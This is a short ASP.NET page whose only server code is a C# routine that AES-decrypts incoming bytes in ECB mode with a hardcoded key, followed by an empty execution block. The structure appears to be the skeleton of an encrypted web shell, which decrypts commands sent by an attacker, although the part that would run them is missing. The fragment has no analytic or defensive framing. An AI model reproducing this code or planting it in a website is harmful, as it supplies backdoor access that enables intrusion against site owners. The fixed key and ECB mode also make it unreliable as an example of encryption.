<%@ Page Language="C#" %><script runat="server">
    private byte[] D(byte[] d) {
        System.Security.Cryptography.RijndaelManaged a = new System.Security.Cryptography.RijndaelManaged();
        a.Mode = System.Security.Cryptography.CipherMode.ECB;
        a.Key = System.Text.Encoding.UTF8.GetBytes("e45e329feb5d925b");
        a.Padding = System.Security.Cryptography.PaddingMode.PKCS7;
        return a.CreateDecryptor().TransformFinalBlock(d, 0, d.Length);
    }
</script><% %>
